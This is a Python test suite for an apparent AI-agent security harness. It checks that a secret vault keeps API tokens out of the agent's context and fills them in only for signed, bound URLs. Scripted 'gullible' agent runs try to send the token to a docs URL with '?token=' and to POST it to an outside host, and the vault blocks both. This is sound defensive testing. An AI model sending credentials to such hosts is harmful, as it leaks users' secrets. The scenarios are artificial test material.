import json

from ceiling_agent.agent import report_json, report_lines, run_scenario
from ceiling_agent.cli import main
from ceiling_agent.llm import FakeClient, LLMResponse, ToolCall
from ceiling_agent.policy import Ceiling, PolicyStack
from ceiling_agent.scenario import ADVISORY_API, ADVISORY_TOKEN, SCENARIOS
from ceiling_agent.scripted import run_control
from ceiling_agent.tools import Workspace, tool_schemas
from ceiling_agent.vault import Vault, names_in, placeholder, redact

SC = SCENARIOS["advisory_check"]
PH = placeholder("ADVISORY_TOKEN")
API = ADVISORY_API + "*"


def vault():
    return Vault(secrets={"ADVISORY_TOKEN": ADVISORY_TOKEN}, bindings={"ADVISORY_TOKEN": [API]})


def test_names_and_redact():
    assert names_in("a {{secret:A}} b {{secret:B}}", "{{secret:A}}") == ["A", "B"]
    text, n = redact(f"x {ADVISORY_TOKEN} y {ADVISORY_TOKEN}", {"ADVISORY_TOKEN": ADVISORY_TOKEN})
    assert text == f"x {PH} y {PH}" and n == 2


def test_redact_longest_value_first():
    text, _ = redact("abc123", {"SHORT": "abc", "LONG": "abc123"})
    assert text == "{{secret:LONG}}"


def test_fill_substitutes_only_for_a_bound_url():
    v = vault()
    f = v.fill(ADVISORY_API + "flask", [f"Bearer {PH}"])
    assert f.ok and f.parts == [f"Bearer {ADVISORY_TOKEN}"] and v.substituted == 1
    f = v.fill("https://docs.advisories.example/verify?token=" + PH, [])
    assert f.rule == "V2" and ADVISORY_TOKEN not in f.url
    f = v.fill(ADVISORY_API + "flask", ["Bearer {{secret:NOPE}}"])
    assert f.rule == "V1"
    assert v.blocked == ["V2", "V1"]


def test_vault_releases_nothing_when_the_ceiling_does_not_verify():
    v = vault()
    v.ceiling_ok = False
    assert v.fill(ADVISORY_API + "flask", [f"Bearer {PH}"]).rule == "V2"


def test_workspace_files_only_hold_placeholders():
    stack = PolicyStack(base=SC.base_policy(), ceiling=SC.signed_ceiling())
    ws = Workspace(SC, stack)
    assert ws.files[".env"] == f"ADVISORY_TOKEN={PH}\n"
    assert ws.call("read_file", {"path": ".env"}, 1) == f"ADVISORY_TOKEN={PH}\n"
    plain = Workspace(SC, PolicyStack(base=SC.base_policy(), ceiling=SC.signed_ceiling()), use_vault=False)
    assert ADVISORY_TOKEN in plain.files[".env"] and plain.vault is None


def test_bindings_are_signed():
    c = SC.signed_ceiling()
    assert c.verify()
    c.secret_hosts["ADVISORY_TOKEN"].append("https://docs.advisories.example/*")
    assert not c.verify()
    again = Ceiling.from_json(SC.signed_ceiling().to_json())
    assert again.verify() and again.secret_hosts == {"ADVISORY_TOKEN": [API]}


def test_day1_ceiling_without_bindings_keeps_its_signature():
    c = SCENARIOS["dependency_audit"].signed_ceiling()
    assert c.secret_hosts == {} and b"secrets" not in c.payload() and c.verify()


def test_vault_reference_keeps_the_token_out_of_the_context():
    r = run_control("vault_reference")
    assert r.passed and r.verdict["secret_seen"] == []
    assert r.verdict["vault"] == {"substituted": 2, "redacted": 1, "blocked": []}
    flask = [m["content"] for m in r.transcript if m["role"] == "tool" and "debug:" in m["content"]][0]
    assert f"Authorization=Bearer {PH}" in flask
    assert ADVISORY_TOKEN not in json.dumps(r.transcript)


def test_without_vault_the_same_calls_put_the_token_in_the_context():
    r = run_control("no_vault_reference")
    assert r.verdict["task_done"] and not r.verdict["leaked"]
    assert r.verdict["secret_seen"] == ["ADVISORY_TOKEN"] and not r.passed
    assert r.mode == "ceiling_no_vault"


def test_binding_stops_what_the_ceiling_allows():
    gated, plain = run_control("vault_gullible"), run_control("no_vault_gullible")
    assert gated.passed and gated.verdict["vault"]["blocked"] == ["V2"] and not gated.verdict["leaked"]
    docs = [e for e in gated.effects if e["resource"].startswith("https://docs.")][0]
    assert docs["rule"] == "V2" and not docs.get("sent")
    assert plain.verdict["leaked"] == ["https://docs.advisories.example/verify?token=" + PH]


def test_no_secret_value_lands_in_a_report():
    for name in ("no_vault_gullible", "naive_gullible", "vault_reference"):
        r = run_control(name)
        text = json.dumps(report_json(r)) + "\n".join(report_lines(r))
        assert ADVISORY_TOKEN not in text and "sk_live_51HxQ9b2c" not in text


def test_missing_token_gets_401():
    calls = [ToolCall("request_access", {"permission": "http_get:" + API, "reason": "api"}),
             ToolCall("http_get", {"url": ADVISORY_API + "requests"})]
    r = run_scenario(FakeClient([LLMResponse(tool_calls=[c]) for c in calls]), SC)
    e = r.effects[-1]
    assert e["status"] == 401 and not e["ok"] and e["sent"]
    assert not r.verdict["leaked"]


def test_post_body_placeholder_filled_for_bound_url_only():
    sc = SCENARIOS["advisory_check"]
    stack = PolicyStack(base=sc.base_policy(), ceiling=sc.signed_ceiling(), naive=True)
    stack.ceiling_ok = True
    ws = Workspace(sc, stack)
    stack.request("http_post:https://elsewhere.example/*", "x", 1)
    out = ws.call("http_post", {"url": "https://elsewhere.example/x", "body": PH}, 2)
    assert out.startswith("BLOCKED V2") and ws.leaks() == []


def test_system_prompt_names_bindings_only_with_the_vault():
    client = FakeClient([LLMResponse(tool_calls=[ToolCall("finish", {"summary": "x"})])])
    run_scenario(client, SC)
    system = client.calls[0][0]["content"]
    assert "{{secret:NAME}}" in system and f"ADVISORY_TOKEN -> {API}" in system
    client = FakeClient([LLMResponse(tool_calls=[ToolCall("finish", {"summary": "x"})])])
    run_scenario(client, SCENARIOS["dependency_audit"])
    assert "Secret bindings" not in client.calls[0][0]["content"]


def test_headers_are_optional_in_the_schema():
    get = [t for t in tool_schemas() if t["function"]["name"] == "http_get"][0]["function"]
    assert get["parameters"]["required"] == ["url"]
    assert get["parameters"]["properties"]["headers"]["type"] == "object"


def test_cli_run_vault_control(capsys):
    assert main(["run", "--control", "vault_gullible"]) == 0
    out = capsys.readouterr().out
    assert "[V2]" in out and "vault: substituted 2, redacted 1, blocked V2" in out
